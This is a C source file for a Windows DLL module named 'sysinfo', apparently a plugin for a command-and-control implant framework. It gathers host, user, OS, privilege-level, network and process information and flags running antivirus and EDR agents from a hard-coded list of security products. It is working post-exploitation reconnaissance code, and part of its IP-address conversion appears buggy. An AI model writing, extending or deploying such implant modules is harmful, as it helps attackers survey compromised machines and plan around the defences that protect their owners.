/* winsock2 + iphlpapi MUST come before module_interface.h's pull-in of
 * windows.h, otherwise GetAdaptersAddresses / PIP_ADAPTER_ADDRESSES /
 * WSAAddressToStringW stay undeclared. WIN32_LEAN_AND_MEAN keeps the
 * legacy winsock.h out of <windows.h> so the two don't clash. */
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0601
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN 1
#endif
#include <winsock2.h>
#include <ws2tcpip.h>
#include <iphlpapi.h>
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")
#include "../../module_interface.h"
#include <tlhelp32.h>

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "sysinfo",
    .description = "Comprehensive system enumeration for situational awareness"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Bounds-checked append. _vsnprintf returns the count that *would* have been
// written excluding the NUL, so a return >= capacity means truncation — we
// clamp to capacity-1 and NUL-terminate. Callers can compare pos against
// capacity after the call to detect overflow.
static int append(char* buf, int pos, int capacity, const char* fmt, ...) {
    if (pos < 0 || pos >= capacity) return pos;
    va_list ap;
    va_start(ap, fmt);
    int avail = capacity - pos;
    int n = _vsnprintf(buf + pos, avail, fmt, ap);
    va_end(ap);
    if (n < 0) {
        // Encoding error — keep the tail NUL-terminated.
        buf[capacity - 1] = '\0';
        return pos;
    }
    if (n >= avail) {
        // Truncated; pos sits on the terminator we just wrote.
        return capacity - 1;
    }
    return pos + n;
}

MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    UNREFERENCED_PARAMETER(args);
    UNREFERENCED_PARAMETER(args_len);

    DWORD capacity = 16384;
    char* buf = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);
    if (!buf) return MOD_ERROR;
    int pos = 0;

    // -- OS Info --
    pos = append(buf, pos, capacity, "=== OS INFO ===\r\n");

    // RtlGetVersion is the supported replacement for the deprecated
    // GetVersionEx[AW]; it reports the true OS version regardless of
    // manifest-guarded shims. Resolved once per process via ntdll.
    typedef LONG (WINAPI* RtlGetVersion_t)(LPOSVERSIONINFOW);
    RtlGetVersion_t pRtlGetVersion = (RtlGetVersion_t)(void*)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    OSVERSIONINFOW os = { sizeof(os) };
    if (pRtlGetVersion) pRtlGetVersion(&os);

    char hostname[MAX_COMPUTERNAME_LENGTH + 1] = { 0 };
    DWORD hn_len = sizeof(hostname);
    GetComputerNameA(hostname, &hn_len);
    char username[256] = { 0 };
    DWORD un_len = sizeof(username);
    GetUserNameA(username, &un_len);

    pos = append(buf, pos, capacity, "Hostname: %s\r\nUser: %s\r\nOS: %lu.%lu.%lu\r\n",
                 hostname, username, os.dwMajorVersion, os.dwMinorVersion, os.dwBuildNumber);

    SYSTEM_INFO si;
    GetSystemInfo(&si);
    pos = append(buf, pos, capacity, "Arch: %s\r\nProcessors: %lu\r\n",
                 (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64) ? "x64" : "x86",
                 si.dwNumberOfProcessors);

    // -- Integrity Level --
    HANDLE hToken;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        DWORD len = 0;
        GetTokenInformation(hToken, TokenIntegrityLevel, NULL, 0, &len);
        if (len > 0) {
            PTOKEN_MANDATORY_LABEL label = (PTOKEN_MANDATORY_LABEL)HeapAlloc(GetProcessHeap(), 0, len);
            if (label && GetTokenInformation(hToken, TokenIntegrityLevel, label, len, &len)) {
                DWORD il = *GetSidSubAuthority(label->Label.Sid,
                           *GetSidSubAuthorityCount(label->Label.Sid) - 1);
                const char* level = "Unknown";
                if (il >= 0x4000) level = "System";
                else if (il >= 0x3000) level = "High";
                else if (il >= 0x2000) level = "Medium";
                else level = "Low";
                pos = append(buf, pos, capacity, "Integrity: %s (%lu)\r\n", level, il);
            }
            if (label) HeapFree(GetProcessHeap(), 0, label);
        }
        CloseHandle(hToken);
    }

    // -- Network Adapters --
    pos = append(buf, pos, capacity, "\r\n=== NETWORK ===\r\n");
    ULONG adapter_len = 0;
    GetAdaptersAddresses(AF_UNSPEC, 0, NULL, NULL, &adapter_len);
    if (adapter_len > 0) {
        PIP_ADAPTER_ADDRESSES adapters = (PIP_ADAPTER_ADDRESSES)HeapAlloc(GetProcessHeap(), 0, adapter_len);
        if (adapters && GetAdaptersAddresses(AF_UNSPEC, 0, NULL, adapters, &adapter_len) == NO_ERROR) {
            PIP_ADAPTER_ADDRESSES a = adapters;
            while (a) {
                char name[256];
                WideCharToMultiByte(CP_ACP, 0, a->FriendlyName, -1, name, sizeof(name), NULL, NULL);
                pos = append(buf, pos, capacity, "Adapter: %s\r\n", name);

                PIP_ADAPTER_UNICAST_ADDRESS ua = a->FirstUnicastAddress;
                while (ua) {
                    // WSAAddressToStringA is deprecated in favour of the W
                    // variant. The W form takes a wide-char buffer we
                    // immediately convert to UTF-8 / ACP for the report.
                    WCHAR waddr[128] = { 0 };
                    DWORD waddr_len = 0; // in WCHARs, per the W signature
                    if (WSAAddressToStringW(ua->Address.lpSockaddr,
                                           ua->Address.iSockaddrLength,
                                           NULL, waddr, &waddr_len)) {
                        char addr[128] = { 0 };
                        WideCharToMultiByte(CP_ACP, 0, waddr, -1, addr, sizeof(addr) - 1, NULL, NULL);
                        pos = append(buf, pos, capacity, "  IP: %s\r\n", addr);
                    }
                    ua = ua->Next;
                }
                a = a->Next;
            }
        }
        if (adapters) HeapFree(GetProcessHeap(), 0, adapters);
    }

    // -- Processes --
    pos = append(buf, pos, capacity, "\r\n=== PROCESSES ===\r\n");
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap != INVALID_HANDLE_VALUE) {
        // The build is UNICODE, so Process32First/Next resolve to the W
        // variants. Use PROCESSENTRY32W to match the wide szExeFile and
        // _wcsicmp for the AV list comparison below.
        PROCESSENTRY32W pe = { sizeof(pe) };
        if (Process32First(hSnap, &pe)) {
            do {
                char exe[MAX_PATH];
                WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1, exe, sizeof(exe), NULL, NULL);
                pos = append(buf, pos, capacity, "  PID %5lu  %s\r\n",
                             pe.th32ProcessID, exe);
            } while (Process32Next(hSnap, &pe) && pos < (int)(capacity - 256));
        }
        CloseHandle(hSnap);
    }

    // -- AV/EDR Detection --
    pos = append(buf, pos, capacity, "\r\n=== SECURITY PRODUCTS ===\r\n");
    static const WCHAR* av_processes[] = {
        L"MsMpEng.exe", L"MsSense.exe",        // Defender / Defender for Endpoint
        L"cb.exe",      L"CbOsR.exe",          // Carbon Black
        L"CylanceSvc.exe",                      // Cylance
        L"csfalconservice.exe",                 // CrowdStrike
        L"SentinelAgent.exe",                   // SentinelOne
        L"xagt.exe",                            // FireEye
        NULL
    };

    hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe = { sizeof(pe) };
        if (Process32First(hSnap, &pe)) {
            do {
                for (int i = 0; av_processes[i]; i++) {
                    if (_wcsicmp(pe.szExeFile, av_processes[i]) == 0) {
                        char exe[MAX_PATH];
                        WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1, exe, sizeof(exe), NULL, NULL);
                        pos = append(buf, pos, capacity, "  [!] %s (PID %lu)\r\n",
                                     exe, pe.th32ProcessID);
                    }
                }
            } while (Process32Next(hSnap, &pe));
        }
        CloseHandle(hSnap);
    }

    *output = (PBYTE)buf;
    *output_len = pos;
    return MOD_SUCCESS;
}
